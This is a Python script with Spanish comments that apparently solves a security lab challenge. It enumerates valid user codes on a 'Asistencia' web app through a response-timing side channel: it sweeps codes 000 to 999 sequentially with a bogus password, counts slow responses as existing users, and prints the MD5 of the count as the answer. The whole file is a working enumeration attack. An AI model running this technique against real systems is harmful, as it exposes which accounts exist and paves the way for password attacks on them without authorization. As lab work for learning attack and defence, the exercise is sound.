#!/usr/bin/env python3
# Cuenta cuantos asistentes hay en el laboratorio Asistencia midiendo el tiempo
# de respuesta: un codigo que existe tarda ~1 s (el server verifica la clave),
# uno que no existe corta en ~60 ms. Mando los pedidos de a uno porque si van
# en paralelo el tiempo deja de servir.

import time
import hashlib
import requests

BASE = "https://chl-75682382-7993-4fc0-80d2-d97ab59c4f88-asistencia.softwareseguro.com.ar/index.php"
CLAVE = "xxxx"        # cualquier clave invalida, no me interesa la clave
UMBRAL = 0.40         # arriba de esto lo cuento como asistente

sesion = requests.Session()
sesion.headers.update({
    "User-Agent": "Mozilla/5.0",
    "Content-Type": "application/x-www-form-urlencoded",
    "Origin": BASE.rsplit("/", 1)[0],
    "Referer": BASE,
})


def medir(codigo):
    data = {"codigo": f"{codigo:03d}", "clave": CLAVE}
    inicio = time.perf_counter()
    try:
        r = sesion.post(BASE, data=data, timeout=15)
        return time.perf_counter() - inicio, r.status_code
    except requests.RequestException:
        return None, None


print("Barriendo 000 a 999...")
asistentes = []
for c in range(1000):
    t, st = medir(c)
    if t is None:
        continue
    if t >= UMBRAL:
        asistentes.append(c)
        print(f"  {c:03d}  {t*1000:7.0f} ms")

n = len(asistentes)
print(f"\nAsistentes: {n}")
print(f'MD5("{n}") = {hashlib.md5(str(n).encode()).hexdigest()}')
